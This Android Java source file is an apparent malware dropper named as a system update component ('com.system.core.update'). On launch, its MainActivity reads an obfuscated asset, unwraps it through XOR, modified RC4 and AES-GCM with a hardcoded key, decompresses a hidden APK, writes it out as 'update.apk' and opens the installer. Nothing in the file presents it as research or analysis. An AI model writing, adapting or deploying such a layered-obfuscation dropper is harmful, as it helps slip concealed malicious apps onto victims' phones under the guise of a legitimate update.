package com.system.core.update;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Base64;
import android.widget.Toast;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.util.Arrays;
import java.util.zip.Inflater;
import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;

public class MainActivity extends Activity {
    private final byte[] AES_KEY = hexToBytes("5ad006963ee3e3e0537dc6cb44b14de4a4ed8626df53911b3d28d969f09ccdb9");

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        new Thread(() -> {
            try {
                // 1. Read encrypted payload
                InputStream is = getAssets().open("d83tav4o");
                ByteArrayOutputStream baos = new ByteArrayOutputStream();
                byte[] buf = new byte[4096];
                int len;
                while ((len = is.read(buf)) != -1) baos.write(buf, 0, len);
                is.close();
                byte[] raw = baos.toByteArray();

                // 2. Extract v1 (16), v3 (16), v5 (rest)
                byte[] v1 = Arrays.copyOfRange(raw, 0, 16);
                byte[] v3 = Arrays.copyOfRange(raw, 16, 32);
                byte[] v5 = Arrays.copyOfRange(raw, 32, raw.length);

                // 3. XOR v5 with v1
                for (int i = 0; i < v5.length; i++) v5[i] ^= v1[i % 16];

                // 4. RC4 Decrypt with v3
                int[] S = new int[256];
                for (int i = 0; i < 256; i++) S[i] = i;
                int j = 0;
                for (int r = 0; r < 4; r++) {
                    for (int i = 0; i < 256; i++) {
                        j = (j + S[i] + (v3[i % 16] & 0xFF)) & 0xFF;
                        int temp = S[i]; S[i] = S[j]; S[j] = temp;
                    }
                }
                int i = 0; j = 0;
                for (int k = 0; k < v5.length; k++) {
                    i = (i + 1) & 0xFF;
                    j = (j + S[i]) & 0xFF;
                    int temp = S[i]; S[i] = S[j]; S[j] = temp;
                    int t = (S[i] + S[j]) & 0xFF;
                    v5[k] ^= S[t];
                }

                // 5. AES-GCM Decrypt
                byte[] iv = Arrays.copyOfRange(v5, 0, 12);
                byte[] cipherText = Arrays.copyOfRange(v5, 12, v5.length);
                Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
                SecretKeySpec keySpec = new SecretKeySpec(AES_KEY, "AES");
                GCMParameterSpec gcmSpec = new GCMParameterSpec(128, iv);
                cipher.init(Cipher.DECRYPT_MODE, keySpec, gcmSpec);
                byte[] compressed = cipher.doFinal(cipherText);

                // 6. Zlib Decompress (skip MSZ1 header)
                Inflater inflater = new Inflater();
                inflater.setInput(Arrays.copyOfRange(compressed, 4, compressed.length));
                ByteArrayOutputStream zout = new ByteArrayOutputStream();
                byte[] zbuf = new byte[4096];
                while (!inflater.finished()) {
                    int count = inflater.inflate(zbuf);
                    zout.write(zbuf, 0, count);
                }
                inflater.end();
                byte[] container = zout.toByteArray();

                // 7. MSP1 Parse
                int offset = 4 + 4 + 2;
                int fnLen = ((container[10] & 0xFF) | ((container[11] & 0xFF) << 8));
                offset += fnLen;
                int apkLen = ((container[offset] & 0xFF) | ((container[offset+1] & 0xFF) << 8) | ((container[offset+2] & 0xFF) << 16) | ((container[offset+3] & 0xFF) << 24));
                offset += 4;
                byte[] apkBytes = Arrays.copyOfRange(container, offset, offset + apkLen);

                // 8. Write APK & Install
                File apkFile = new File(getCacheDir(), "update.apk");
                FileOutputStream fos = new FileOutputStream(apkFile);
                fos.write(apkBytes);
                fos.close();

                Handler mainHandler = new Handler(Looper.getMainLooper());
                mainHandler.post(() -> {
                    Intent intent = new Intent(Intent.ACTION_VIEW);
                    intent.setDataAndType(Uri.fromFile(apkFile), "application/vnd.android.package-archive");
                    intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_GRANT_READ_URI_PERMISSION);
                    startActivity(intent);
                    finish();
                });

            } catch (Exception e) {
                e.printStackTrace();
            }
        }).start();
    }

    private byte[] hexToBytes(String s) {
        int len = s.length();
        byte[] data = new byte[len / 2];
        for (int i = 0; i < len; i += 2) {
            data[i / 2] = (byte) ((Character.digit(s.charAt(i), 16) << 4) + Character.digit(s.charAt(i+1), 16));
        }
        return data;
    }
}
